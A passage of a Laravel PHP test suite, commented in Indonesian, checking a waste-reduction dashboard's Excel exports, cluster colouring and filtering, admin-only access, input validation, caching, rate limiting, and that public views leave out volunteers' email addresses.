        $this->assertSame(['Desa Minus', -0.1, 'Merah'], [$ws->getCell('A14')->getValue(), $ws->getCell('B14')->getValue(), $ws->getCell('C14')->getValue()]);
        $this->assertSame(PenguranganSampah::KLASTER['merah']['rgb'], $ws->getStyle('C14')->getFill()->getStartColor()->getRGB());
        // Kelurahan tanpa klaster ("-"): tanpa fill
        $tanpa = new CapaianProgramSheet(['bulan' => $this->bulan, 'klaster' => null, 'kelurahan' => collect(['x|y' => collect([(object) ['desa' => 'Desa Nol', 'persen' => null, 'klaster' => null]])]),
            'lokasi' => collect([(object) ['id_lokasi' => 'x', 'nama_lokasi' => 'Lokasi X', 'persen' => null, 'klaster' => null,
                'kecamatan' => collect([(object) ['id_kecamatan' => 'y', 'kecamatan' => 'Kec Y', 'persen' => null, 'klaster' => null]])]])]);
        file_put_contents($path, Excel::raw($tanpa, \Maatwebsite\Excel\Excel::XLSX));
        $wsTanpa = \PhpOffice\PhpSpreadsheet\IOFactory::load($path)->getActiveSheet();
        unlink($path);
        $this->assertSame('-', $wsTanpa->getCell('C5')->getValue());
        $this->assertSame(\PhpOffice\PhpSpreadsheet\Style\Fill::FILL_NONE, $wsTanpa->getStyle('C5')->getFill()->getFillType());
        $this->assertSame('0.00%', $ws->getStyle('B5')->getNumberFormat()->getFormatCode());
        // Baris sekat antar lokasi (7): merge A:C, tanpa border
        $this->assertContains('A7:C7', array_values($ws->getMergeCells()));
        foreach (['A7', 'B7', 'C7'] as $sel) {
            $b = $ws->getStyle($sel)->getBorders();
            foreach ([$b->getTop(), $b->getBottom(), $b->getLeft(), $b->getRight()] as $sisi) {
                $this->assertSame(\PhpOffice\PhpSpreadsheet\Style\Border::BORDER_NONE, $sisi->getBorderStyle(), $sel);
            }
        }

        // Filter klaster ikut: merah hanya Lokasi Minus, kuning hanya Kabupaten Beta
        $merah = (new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan, 'klaster' => 'merah'])))->array();
        $this->assertStringContainsString('Klaster Merah', $merah[0][0]);
        $this->assertSame(['Lokasi Minus', 'Kec Minus', 'Desa Minus'], array_values(array_filter(array_column(array_slice($merah, 2), 0), fn ($n) => $n && $n !== 'Kelurahan')));
        $kuning = (new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan, 'klaster' => 'kuning'])))->array();
        $this->assertSame(['Kabupaten Beta', 'Kec Beta', 'Desa Dua'], array_values(array_filter(array_column(array_slice($kuning, 2), 0), fn ($n) => $n && $n !== 'Kelurahan')));
    }

    public function test_export_capaian_program_rejected_for_kepala_and_pt(): void
    {
        // Middleware role proyek menolak dengan redirect ke home (pola sama dengan rekapsampah/export)
        $this->loginAs('kepala');
        $this->get('dashboard-pengurangan-sampah/export-capaian')->assertRedirect(route('home'));
        $this->loginAs('pt', ['email' => $this->d['pt_hijau']->npsn]);
        $this->get('dashboard-pengurangan-sampah/export-capaian')->assertRedirect(route('home'));
    }

    public function test_export_capaian_program_matches_dashboard_and_handles_empty_data(): void
    {
        // Kelurahan berketua yang hanya berdata di bulan lain (tetap muncul, persen kosong)
        $desaKosong = Desa::factory()->create(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'desa' => 'Desa Kosong']);
        $mhs = Mahasiswa::factory()->create(['location_program' => $this->d['lokasiA']->id, 'kodept' => $this->d['pt_hijau']->npsn]);
        Pjdesa::create(['email' => $mhs->email, 'id_desa' => $desaKosong->id_desa]);
        Mahasiswa_lokasi::create(['tahun' => (int) date('Y'), 'id_mahasiswa' => $mhs->id_mahasiswa, 'id_desa' => $desaKosong->id_desa, 'user_in_up' => $mhs->email]);
        // Data bulan lain tidak boleh ikut ke bulan terpilih
        $this->logSampah($mhs, now()->subMonths(2)->format('Y-m'), 90);
        // Kelurahan tepat 20% -> Hijau (ambang >= 20%)
        $this->ketua('pas', 'Univ Pas', $this->d['lokasiA'], Desa::factory()->create(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'desa' => 'Desa Pas']), 20);

        $this->loginAs('admin');
        $rows = (new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan])))->array();
        $baris = collect(array_slice($rows, 2))->filter(fn ($r) => $r[0] && $r[0] !== 'Kelurahan')->keyBy(0);

        // Angka layar dashboard (bulan sama): lokasi, kecamatan, kelurahan per kecamatan
        $persenKe = fn ($p) => $p === null ? '-' : round($p / 100, 4);
        $klasterKe = fn ($k) => $k ? PenguranganSampah::KLASTER[$k]['label'] : '-';
        $layar = $this->get('dashboard-pengurangan-sampah?bulan='.$this->bulan)->assertOk()->viewData('laporan');
        foreach ($layar['kecamatan'] as $lokasi) {
            $this->assertEquals([$persenKe($lokasi->persen), $klasterKe($lokasi->klaster)], array_slice($baris[$lokasi->nama_lokasi], 1));
            foreach ($lokasi->kecamatan as $kec) {
                $this->assertEquals([$persenKe($kec->persen), $klasterKe($kec->klaster)], array_slice($baris[$kec->kecamatan], 1));
                $kel = $this->get('dashboard-pengurangan-sampah?bulan='.$this->bulan.'&kecamatan='.$kec->id_kecamatan)->assertOk()->viewData('laporan')['kelurahan'];
                $this->assertNotEmpty($kel);
                foreach ($kel as $k) {
                    $this->assertEquals([$persenKe($k->persen), $klasterKe($k->klaster)], array_slice($baris[$k->desa], 1), $k->desa);
                }
            }
        }
        $this->assertSame(['Desa Kosong', '-', '-'], $baris['Desa Kosong']);
        $this->assertSame(['Desa Pas', 0.2, 'Hijau'], $baris['Desa Pas']);

        // Kecamatan tanpa kelurahan: tidak error, hanya baris lokasi + kecamatan
        $kosong = (new CapaianProgramSheet(['bulan' => $this->bulan, 'klaster' => null, 'kelurahan' => collect(), 'lokasi' => collect([(object) [
            'id_lokasi' => 'x', 'nama_lokasi' => 'Lokasi X', 'persen' => null, 'klaster' => null,
            'kecamatan' => collect([(object) ['id_kecamatan' => 'y', 'kecamatan' => 'Kec Y', 'persen' => null, 'klaster' => null]]),
        ]])]))->array();
        $this->assertSame([['Lokasi X', '-', '-'], ['Kec Y', '-', '-']], array_slice($kosong, 2));
    }

    public function test_export_capaian_button_and_download_only_for_admin(): void
    {
        $this->get('dashboard-pengurangan-sampah/export-capaian')->assertRedirect(route('login'));

        foreach ([['kepala', []], ['pt', ['email' => $this->d['pt_hijau']->npsn]]] as [$role, $attr]) {
            $this->loginAs($role, $attr);
            $this->get('dashboard-pengurangan-sampah')->assertOk()->assertDontSee('export-capaian', false);
            $this->get('dashboard-pengurangan-sampah', ['X-Requested-With' => 'XMLHttpRequest'])->assertOk()->assertDontSee('export-capaian', false);
        }

        $this->loginAs('admin');
        $this->get('dashboard-pengurangan-sampah')->assertOk()->assertSee('dashboard-pengurangan-sampah/export-capaian', false);
    }

    public function test_guest_can_download_capaian_program_with_validation_cache_and_throttle(): void
    {
        $url = 'login/laporan/export?bulan='.$this->bulan;
        $this->get($url)->assertOk()->assertDownload('capaian-program-'.$this->bulan.'.xlsx');
        $this->getJson('login/laporan/export?bulan=9999-12')->assertUnprocessable()->assertJsonValidationErrors('bulan');
        $this->getJson('login/laporan/export?klaster=ungu')->assertUnprocessable()->assertJsonValidationErrors('klaster');

        // Hanya agregat: tanpa email/no. HP/nama ketua
        $data = app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan]);
        foreach (['hijau', 'kuning', 'merah', 'kosong'] as $k) {
            $this->assertStringNotContainsString($this->d['ketua_'.$k]->email, serialize($data));
            $this->assertStringNotContainsString($this->d['ketua_'.$k]->nama, serialize($data));
            $this->assertStringNotContainsString((string) $this->d['ketua_'.$k]->phone, serialize($data));
        }

        // Unduhan berulang memakai cache: tanpa query DB
        DB::enableQueryLog();
        $this->get($url)->assertOk();
        $this->assertSame([], DB::getQueryLog());
        DB::disableQueryLog();

        // Throttle 10/menit (2 request sukses + 2 ditolak validasi di atas sudah terhitung)
        for ($i = 0; $i < 6; $i++) {
            $this->get($url)->assertOk();
        }
        $this->get($url)->assertStatus(429);
        // Route admin tetap ada
        $this->assertTrue(\Illuminate\Support\Facades\Route::has('dashboard-pengurangan-sampah.export-capaian'));
    }

    public function test_klaster_filters_rows_without_recalculating(): void
    {
        $this->assertTrue($this->publik(['klaster' => 'merah'])['kecamatan']->isEmpty());
        $this->get('login/laporan?klaster=merah')->assertOk()->assertSee('Tidak ada kecamatan pada klaster ini');

        $this->wilayahMinus();
        Cache::flush();
        $merah = $this->publik(['klaster' => 'merah']);
        $this->assertSame(['Lokasi Minus'], $merah['kecamatan']->pluck('nama_lokasi')->all());
        $this->assertSame('merah', $merah['params']['klaster']);
        // Total tidak ikut filter: 1 - (75 + 85 + 95 + 110) / 400
        $this->assertEquals(8.75, $merah['total_keseluruhan']->persen_pengurangan);

        $this->assertSame(['Kota Alfa'], $this->publik(['klaster' => 'hijau'])['kecamatan']->pluck('nama_lokasi')->all());
        $this->assertSame(['Kabupaten Beta'], $this->publik(['klaster' => 'kuning'])['kecamatan']->pluck('nama_lokasi')->all());

        $pt = $this->publik(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $this->d['desaA']->id_desa, 'klaster' => 'hijau']);
        $this->assertSame(['Univ Hijau'], $pt['kelompok']->pluck('nama_pt')->all());
        $this->assertEquals(25.0, $pt['kelompok']->first()->persen_pt);

        $this->get('login/laporan?klaster=merah')->assertOk()->assertSee('Kec Minus')->assertDontSee('Kec Beta')->assertDontSee('Kec Alfa');
        $this->get('login/laporan?klaster=hijau')->assertOk()->assertSee('Kec Alfa')->assertDontSee('Kec Beta')->assertDontSee('Kec Minus');
        $this->get('login/laporan?klaster=kuning')->assertOk()->assertSee('Kec Beta')->assertDontSee('Kec Alfa');
    }

    public function test_jumlah_ketua_counts_ketua_per_pt_in_kelurahan_and_matches_dashboard(): void
    {
        $pt = $this->d['pt_hijau'];
        foreach ([['Ketua Dua', $this->d['desaA']], ['Ketua Lain Desa', $this->d['desaC']]] as [$nama, $desa]) {
            $mhs = Mahasiswa::factory()->create(['kodept' => $pt->npsn, 'nama' => $nama, 'location_program' => $this->d['lokasiA']->id]);
            Pjdesa::create(['email' => $mhs->email, 'id_desa' => $desa->id_desa]);
        }
        // Mahasiswa biasa (bukan ketua) tidak dihitung
        Mahasiswa::factory()->create(['kodept' => $pt->npsn, 'location_program' => $this->d['lokasiA']->id]);

        $filter = ['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $this->d['desaA']->id_desa];
        $publik = $this->publik($filter)['kelompok']->keyBy('nama_pt');
        $dashboard = app(PenguranganSampahService::class)->drilldown($filter + ['bulan' => null])['kelompok']->keyBy('nama_pt');

        $this->assertSame(2, $publik['Univ Hijau']->jumlah_ketua);
        $this->assertSame(['Ketua Dua', 'Ketua Univ Hijau'], $publik['Univ Hijau']->ketua->all());
        $this->assertSame($dashboard['Univ Hijau']->jumlah_ketua, $publik['Univ Hijau']->jumlah_ketua);
        // Tiap ketua punya baris detail walau belum mengisi capaian
        $this->assertSame(['Ketua Dua', 'Ketua Univ Hijau'], $publik['Univ Hijau']->detail->pluck('nama_ketua')->all());
    }

    public function test_bulan_outside_available_list_is_rejected(): void
    {
        $this->getJson('login/laporan?bulan='.$this->bulan)->assertOk();
        $this->getJson('login/laporan?bulan=1999-01')->assertUnprocessable()->assertJsonValidationErrors('bulan');
        $this->getJson('login/laporan?bulan=9999-12')->assertUnprocessable()->assertJsonValidationErrors('bulan');
    }

    public function test_cached_data_and_html_contain_no_email(): void
    {
        $email = $this->d['ketua_hijau']->email;
        CapaianKegiatan::factory()->create(['email' => $email, 'permasalahan' => 'Masalah Uji', 'bulan' => $this->bulan.'-01']);
        // Pengisi pendataan non-ketua: email & nama tidak boleh tampil
        $pengisi = $this->pengisi($this->d['pt_hijau'], $this->d['lokasiA'], $this->d['desaA'], $this->bulan, 25);
        Cache::flush();

        $this->get('login/laporan?kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$this->d['desaA']->id_desa)->assertOk()
            ->assertSee('Masalah Uji')->assertDontSee($email)->assertDontSee($pengisi->email)->assertDontSee($pengisi->nama);
        // Isi cache halaman login (array store) bebas email pengisi
        $this->assertStringContainsString('Masalah Uji', serialize(Cache::getStore()));
        $this->assertStringNotContainsString($pengisi->email, serialize(Cache::getStore()));

        $data = $this->publik(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $this->d['desaA']->id_desa]);
        $this->assertStringNotContainsString($email, serialize($data));
        $this->assertStringNotContainsString($pengisi->email, serialize($data));
        $this->assertStringNotContainsString($pengisi->email, serialize(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan])));

        // Revisi-5: no. kontak pengisi capaian boleh tampil, email tidak
        $isian = $data['kelompok']->firstWhere('nama_pt', 'Univ Hijau')->capaian->first();
        $this->assertSame($this->d['ketua_hijau']->phone, $isian->phone);
        $this->assertFalse(property_exists($isian, 'email'));

        // Revisi-6: detail = baris capaian + ketua yang belum mengisi, urut nama ketua
        $hijau = $data['kelompok']->firstWhere('nama_pt', 'Univ Hijau');
        $this->assertSame(['Ketua Univ Hijau'], $hijau->detail->pluck('nama_ketua')->all());
        $this->assertSame('Masalah Uji', $hijau->detail->first()->permasalahan);
        $this->assertSame($this->d['ketua_hijau']->phone, $hijau->detail->first()->phone);

        $kosong = $data['kelompok']->firstWhere('nama_pt', 'Univ Tanpa Data')->detail;
        $this->assertCount(1, $kosong);
        $this->assertSame('Ketua Univ Tanpa Data', $kosong->first()->nama_ketua);
        $this->assertSame($this->d['ketua_kosong']->phone, $kosong->first()->phone);
        $this->assertNull($kosong->first()->permasalahan);
        $this->assertNull($kosong->first()->status_capaian);
        $this->assertFalse(property_exists($kosong->first(), 'email'));
        $this->assertFalse(property_exists($hijau, 'ketua_email'));
    }

    public function test_invalid_klaster_is_rejected(): void
    {
        $this->getJson('login/laporan?klaster=ungu')->assertUnprocessable()->assertJsonValidationErrors('klaster');
        $this->getJson('login/laporan?klaster[]=hijau')->assertUnprocessable()->assertJsonValidationErrors('klaster');
        $this->getJson('login/laporan?klaster=')->assertOk();
    }

    public function test_action_button_only_on_default_and_reset_otherwise(): void
    {
        // Guest: Export Excel (bila route publik sudah ada) menggantikan PNG
        $aksi = Route::has('login.laporan.export') ? route('login.laporan.export') : 'data-png-download';
        $this->get('/')->assertOk()
            ->assertSee($aksi, false)->assertDontSee('data-drill-reset', false)
            ->assertSee('Program GRADASI')->assertSee('Capaian Pengurangan Sampah')->assertSee('Dokumen');
        $this->get('login/laporan?bulan='.$this->bulan)->assertOk()->assertSee($aksi, false);
        $this->get('login/laporan?klaster=kuning')->assertOk()->assertSee('data-drill-reset', false)->assertDontSee($aksi, false);
        $this->get('login/laporan?kecamatan='.$this->d['kecA']->id_kecamatan)->assertOk()->assertSee('data-drill-reset', false);
    }

    public function test_dashboard_uses_public_partial_and_inclusive_threshold(): void
    {
        // Kec Alfa tepat 20,00%: hijau di publik & dashboard (>= 20%); Kec Beta 5%: kuning; tidak ada merah
        $legend = ['<span class="badge bg-success">Hijau</span> &ge; 20%;', '<span class="badge bg-warning">Kuning</span> 0% s.d. &lt; 20%;', '<span class="badge bg-danger">Merah</span> &lt; 0%.'];
        $this->get('login/laporan')->assertOk()
            ->assertSeeInOrder($legend, false)
            ->assertSee('<span class="badge bg-success">Hijau</span></t', false)
            ->assertSee('<span class="badge bg-warning">Kuning</span></t', false)
            ->assertDontSee('<span class="badge bg-danger">Merah</span></t', false)
            ->assertDontSee('10% s.d.', false);
        $this->loginAs('kepala');
        $this->get('dashboard-pengurangan-sampah', ['X-Requested-With' => 'XMLHttpRequest'])
            ->assertOk()->assertViewIs('laporan._capaian_publik')
            ->assertSeeInOrder($legend, false)
            ->assertSee('<span class="badge bg-success">Hijau</span></t', false)
            ->assertSee('<span class="badge bg-warning">Kuning</span></t', false)
            ->assertDontSee('<span class="badge bg-danger">Merah</span></t', false)
            ->assertSee('data-png-download', false)->assertSee('name="klaster"', false);
    }

    public function test_admin_sees_export_instead_of_png_in_laporan_kegiatan(): void
    {
        if (! Route::has('dashboard-pengurangan-sampah.export-capaian')) {
            $this->markTestSkipped('Route dashboard-pengurangan-sampah.export-capaian belum ada');
        }

        $this->loginAs('admin');
        $this->get('dashboard-pengurangan-sampah', ['X-Requested-With' => 'XMLHttpRequest'])->assertOk()
            ->assertSee('dashboard-pengurangan-sampah/export-capaian', false)->assertDontSee('data-png-download', false);
        // Guest (login) tidak memakai export dashboard
        auth()->logout();
        $this->get('login/laporan')->assertOk()->assertDontSee('export-capaian', false);
    }

    public function test_kelurahan_with_data_but_without_ketua_is_listed_with_empty_ketua(): void
    {
        $pt = Satuanpendidikan::factory()->create(['nm_lemb' => 'Univ Anggota']);
        $desa = Desa::factory()->create(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'desa' => 'Desa Empat']);
        $this->pengisi($pt, $this->d['lokasiA'], $desa, $this->bulan, 30);

        $data = $this->publik(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $desa->id_desa]);
        $this->assertContains('Desa Empat', $data['kelurahan']->pluck('desa')->all());
        $this->assertEquals(30.0, $data['kelurahan']->firstWhere('desa', 'Desa Empat')->persen);
        $this->assertSame(['Univ Anggota'], $data['kelompok']->pluck('nama_pt')->all());
        $kelompok = $data['kelompok']->first();
        $this->assertSame(0, $kelompok->jumlah_ketua);
        $this->assertTrue($kelompok->ketua->isEmpty());
        $this->assertTrue($kelompok->detail->isEmpty());
        $this->assertEquals(30.0, $kelompok->persen_pt);
        $this->assertSame(1, $kelompok->jumlah_mahasiswa);

        $internal = app(PenguranganSampahService::class)->drilldown(['bulan' => null, 'id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $desa->id_desa])['kelompok']->first();
        $this->assertSame('-', $internal->nama_ketua);
        $this->assertTrue($internal->ketua_email->isEmpty() && $internal->capaian->isEmpty());

        $this->get('login/laporan?kecamatan='.$this->d['kecA']->id_kecamatan.'&desa='.$desa->id_desa)->assertOk()->assertSee('Univ Anggota');

        // Filter kodept: hanya desa/PT dari data PT tsb
        $pt1 = $this->publik(['kodept' => $pt->npsn, 'id_kecamatan' => $this->d['kecA']->id_kecamatan]);
        $this->assertSame(['Desa Empat'], $pt1['kelurahan']->pluck('desa')->all());
        $this->assertSame(['Kota Alfa'], $pt1['kecamatan']->pluck('nama_lokasi')->all());
    }

    public function test_kelurahan_with_data_only_in_other_month_has_null_persen(): void
    {
        $desa = Desa::factory()->create(['id_kecamatan' => $this->d['kecB']->id_kecamatan, 'desa' => 'Desa Lalu']);
        $this->pengisi($this->d['pt_merah'], $this->d['lokasiB'], $desa, now()->subMonths(2)->format('Y-m'), 50);

        $data = $this->publik(['id_kecamatan' => $this->d['kecB']->id_kecamatan]);
        $this->assertSame($this->bulan, $data['params']['bulan']);
        $lalu = $data['kelurahan']->firstWhere('desa', 'Desa Lalu');
        $this->assertNotNull($lalu);
        $this->assertNull($lalu->persen);
        $this->assertNull($lalu->klaster);
    }

    public function test_pengisi_without_location_program_grouped_as_tanpa_lokasi(): void
    {
        $kec = Kecamatan::factory()->create(['kecamatan' => 'Kec Gamma']);
        $desa = Desa::factory()->create(['id_kecamatan' => $kec->id_kecamatan, 'desa' => 'Desa Gamma']);
        $this->pengisi($this->d['pt_merah'], null, $desa, $this->bulan, 40);

        $lokasi = $this->publik()['kecamatan']->firstWhere('nama_lokasi', 'Tanpa Lokasi Program');
        $this->assertNotNull($lokasi);
        $this->assertSame(['Kec Gamma'], $lokasi->kecamatan->pluck('kecamatan')->all());
        // Tanpa lokasi program = tanpa koefisien -> penurunan timbulan tidak dapat dihitung
        $this->assertNull($lokasi->persen);
        $this->assertNull($lokasi->kecamatan->first()->persen);
        $this->assertNull($lokasi->kecamatan->first()->klaster);

        $rows = (new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan])))->array();
        $this->assertContains(['Desa Gamma', '-', '-'], $rows);
    }

    public function test_kelurahan_with_ketua_but_without_any_data_is_hidden(): void
    {
        $desa = Desa::factory()->create(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'desa' => 'Desa Hampa']);
        $this->ketua('hampa', 'Univ Hampa', $this->d['lokasiA'], $desa, null);

        $data = $this->publik(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $desa->id_desa]);
        $this->assertNotContains('Desa Hampa', $data['kelurahan']->pluck('desa')->all());
        $this->assertTrue($data['kelompok']->isEmpty());
        $this->assertNull($data['namaDesa']);

        $rows = (new CapaianProgramSheet(app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan])))->array();
        $this->assertNotContains('Desa Hampa', array_column($rows, 0));
    }

    // QA: angka kelurahan & PT sama di Capaian login, dashboard PT, export, rekap LLDIKTI, peta sebaran
    public function test_qa_angka_kelurahan_dan_pt_konsisten_di_semua_tempat(): void
    {
        // Desa Satu: + pengisi non-ketua Univ Hijau (35%) & PT baru tanpa ketua (10%) -> desa = (25+35+10)/300
        $this->pengisi($this->d['pt_hijau'], $this->d['lokasiA'], $this->d['desaA'], $this->bulan, 35);
        $ptBaru = Satuanpendidikan::factory()->create(['nm_lemb' => 'Univ Baru']);
        $this->pengisi($ptBaru, $this->d['lokasiA'], $this->d['desaA'], $this->bulan, 10);
        $this->d['desaA']->update(['latitude' => -6.9, 'longitude' => 107.6]);
        $idDesa = $this->d['desaA']->id_desa;
        $sampah = app(PenguranganSampahService::class);
        $expectDesa = round(70 / 300 * 100, 2);

        $login = $this->publik(['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $idDesa]);
        $this->assertEquals($expectDesa, $login['kelurahan']->firstWhere('id_desa', $idDesa)->persen);
        $this->assertEquals(30.0, $login['kelompok']->firstWhere('nama_pt', 'Univ Hijau')->persen_pt);
        $this->assertEquals(10.0, $login['kelompok']->firstWhere('nama_pt', 'Univ Baru')->persen_pt);

        $export = $sampah->capaianProgram(['bulan' => $this->bulan]);
        $kunci = $this->d['lokasiA']->id.'|'.$this->d['kecA']->id_kecamatan;
        $this->assertEquals($expectDesa, $export['kelurahan'][$kunci]->firstWhere('desa', 'Desa Satu')->persen);

        // Rekap LLDIKTI tetap % pengelolaan (persen_penurunan), tanpa alias persen_pengurangan
        $rekapDesa = $sampah->rekapLldikti(['bulan' => $this->bulan])->first()->kecamatan->flatMap->desa->firstWhere('id_desa', $idDesa);
        $this->assertObjectNotHasProperty('persen_pengurangan', $rekapDesa);
        $this->assertEquals(0.0, $rekapDesa->persen_penurunan);

        // Dashboard PT Hijau (kodept dikunci): persen kelurahan = persen PT di kelurahan tsb
        $pt = $this->publik(['kodept' => $this->d['pt_hijau']->npsn, 'id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $idDesa]);
        $this->assertEquals(30.0, $pt['kelurahan']->firstWhere('id_desa', $idDesa)->persen);
        $this->assertSame(['Univ Hijau'], $pt['kelompok']->pluck('nama_pt')->all());

        // Peta = total semua bulan dalam tahun (data uji hanya satu bulan)
        $tahun = (int) substr($this->bulan, 0, 4);
        $peta = app(\App\Services\PetaSebaranService::class)->sebaran(['tahun' => $tahun, 'kodept' => null]);
        $this->assertSame($tahun, $peta['periode']['tahun']);
        $this->assertEquals($expectDesa, collect($peta['desa'])->firstWhere('desa', 'Desa Satu')['persen_pengurangan']);
    }

    // QA: memo penempatanData per instance tidak bocor antar filter kodept
    public function test_qa_memo_penempatan_tidak_bocor_antar_filter(): void
    {
        $sampah = app(PenguranganSampahService::class);
        $f = ['bulan' => null, 'id_kecamatan' => null, 'id_desa' => null, 'klaster' => null];

        $merah = $sampah->drilldownPublik(['kodept' => $this->d['pt_merah']->npsn] + $f);
        $semua = $sampah->drilldownPublik($f);
        $merahLagi = $sampah->drilldownPublik(['kodept' => $this->d['pt_merah']->npsn] + $f);

        $this->assertSame(['Kabupaten Beta'], $merah['kecamatan']->pluck('nama_lokasi')->all());
        $this->assertSame(['Kota Alfa', 'Kabupaten Beta'], $semua['kecamatan']->pluck('nama_lokasi')->all());
        $this->assertSame(['Kabupaten Beta'], $merahLagi['kecamatan']->pluck('nama_lokasi')->all());
        // capaianProgram setelah filter PT tetap semua kelurahan
        $this->assertCount(3, $sampah->capaianProgram(['bulan' => null])['kelurahan']->flatten());
    }

    // QA: jumlah query level PT konstan terhadap jumlah PT di kelurahan (tanpa N+1)
    public function test_qa_query_level_pt_tanpa_n_plus_1(): void
    {
        $filter = ['id_kecamatan' => $this->d['kecA']->id_kecamatan, 'id_desa' => $this->d['desaA']->id_desa];
        $hitung = function () use ($filter) {
            DB::flushQueryLog();
            DB::enableQueryLog();
            $this->publik($filter);
            $n = count(DB::getQueryLog());
            DB::disableQueryLog();

            return $n;
        };

        $awal = $hitung();
        foreach (range(1, 4) as $i) {
            $pt = Satuanpendidikan::factory()->create(['nm_lemb' => 'Univ N'.$i]);
            $this->pengisi($pt, $this->d['lokasiA'], $this->d['desaA'], $this->bulan, 10 + $i);
        }
        $this->assertSame($awal, $hitung());
        $this->assertLessThanOrEqual(15, $awal);
    }

    // QA: kelurahan dengan pengisi dari 2 lokasi program tampil di kedua lokasi (export) dengan persen desa yang sama
    public function test_qa_desa_dua_lokasi_program_persen_sama(): void
    {
        $this->pengisi($this->d['pt_merah'], $this->d['lokasiB'], $this->d['desaA'], $this->bulan, 55);

        $export = app(PenguranganSampahService::class)->capaianProgram(['bulan' => $this->bulan]);
        $a = $export['kelurahan'][$this->d['lokasiA']->id.'|'.$this->d['kecA']->id_kecamatan]->firstWhere('desa', 'Desa Satu');
        $b = $export['kelurahan'][$this->d['lokasiB']->id.'|'.$this->d['kecA']->id_kecamatan]->firstWhere('desa', 'Desa Satu');
        $this->assertNotNull($a);
        $this->assertNotNull($b);
        $this->assertEquals($a->persen, $b->persen);
        $this->assertEquals(40.0, $a->persen);
    }

    // Log mentah: N kg total (residu) dengan jumlah jiwa bebas (null/0 = tanpa jiwa)
    private function logMentah(Mahasiswa $mhs, string $bulan, float $n, ?int $jiwa): void
    {
        PendataanPemilahanSampah::factory()->create([
            'email' => $mhs->email, 'tanggal' => $bulan.'-12', 'memilah' => false, 'jumlah_anggota_keluarga' => $jiwa,
            'organik_kg' => 0, 'anorganik_kg' => 0, 'residu_kg' => $n,
        ]);
    }

    // QA: persen lokasi di Capaian == subtotal lokasi-bulan rekap Data Sampah (rasio dari total, bukan rata-rata baris)
    public function test_qa_persen_lokasi_capaian_sama_dengan_subtotal_lokasi_bulan_rekap(): void
    {
        $lokasiC = LokasiProgram::factory()->create(['nama_lokasi' => 'Kota Cakra', 'koefisien_timbulan_sampah' => 0.7]);
        $desa = Desa::factory()->create(['id_kecamatan' => $this->d['kecB']->id_kecamatan, 'desa' => 'Desa Cakra']);
        $mhs = $this->pengisi($this->d['pt_merah'], $lokasiC, $desa, $this->bulan, 0); // N 100, jiwa 100
        $this->logMentah($mhs, $this->bulan, 2.0, 4);
        $this->logMentah($mhs, $this->bulan, 3.0, 6);
        $this->logMentah($mhs, $this->bulan, 9.0, 0);    // tanpa jiwa: tidak ikut
        $this->logMentah($mhs, $this->bulan, 9.0, null); // tanpa jiwa: tidak ikut
        // Bulan lain tidak boleh ikut
        $this->logMentah($mhs, now()->subMonths(2)->format('Y-m'), 50.0, 1);
        // 1 - (100 + 2 + 3) / (0,7 × 110) = -36,36% (negatif apa adanya)
        $expect = round((1 - 105 / 77) * 100, 2);

        $publik = $this->publik(['bulan' => $this->bulan])['kecamatan']->keyBy('id_lokasi');
        $subtotal = app(PenguranganSampahService::class)->dataSampahSubtotal(['bulan' => $this->bulan], false)->keyBy('id');

        $this->assertEquals($expect, $publik[$lokasiC->id]->persen);
        $this->assertSame('merah', $publik[$lokasiC->id]->klaster);
        foreach ([$this->d['lokasiA'], $this->d['lokasiB'], $lokasiC] as $lokasi) {
            $bulan = $subtotal[$lokasi->id]->bulan->firstWhere('bulan', $this->bulan);
            $this->assertNotNull($bulan, $lokasi->nama_lokasi);
            $this->assertEquals($bulan->subtotal->persen_penurunan_timbulan, $publik[$lokasi->id]->persen, $lokasi->nama_lokasi);
            $this->assertEquals($bulan->subtotal->persen_penurunan_timbulan, app(PenguranganSampahService::class)
                ->totalPer('lokasi', ['bulan' => $this->bulan])[$lokasi->id]->persen_penurunan_timbulan, $lokasi->nama_lokasi);
        }
        $this->assertEquals(20.0, $publik[$this->d['lokasiA']->id]->persen);
    }

    // QA: penurunan timbulan negatif (N > koef × jiwa) tampil apa adanya, klaster merah
    public function test_qa_persen_negatif_tampil_apa_adanya(): void
    {
        $lokasi = LokasiProgram::factory()->create(['nama_lokasi' => 'Kota Minus', 'koefisien_timbulan_sampah' => 0.5]);
        $kec = Kecamatan::factory()->create(['kecamatan' => 'Kec Minus']);
        $desa = Desa::factory()->create(['id_kecamatan' => $kec->id_kecamatan, 'desa' => 'Desa Minus']);
        $pt = Satuanpendidikan::factory()->create(['nm_lemb' => 'Univ Minus']);
        $mhs = Mahasiswa::factory()->create(['kodept' => $pt->npsn, 'nama' => 'Ketua Minus', 'location_program' => $lokasi->id]);
        Pjdesa::create(['email' => $mhs->email, 'id_desa' => $desa->id_desa]);
        Mahasiswa_lokasi::create(['tahun' => (int) date('Y'), 'id_mahasiswa' => $mhs->id_mahasiswa, 'id_desa' => $desa->id_desa, 'user_in_up' => $mhs->email]);
        $this->logMentah($mhs, $this->bulan, 6.0, 8); // 1 - 6 / 4 = -50%

        $data = $this->publik(['id_kecamatan' => $kec->id_kecamatan, 'id_desa' => $desa->id_desa]);
        $lok = $data['kecamatan']->firstWhere('nama_lokasi', 'Kota Minus');
        $this->assertEquals(-50.0, $lok->persen);
        $this->assertSame('merah', $lok->klaster);
        $this->assertEquals(-50.0, $lok->kecamatan->first()->persen);
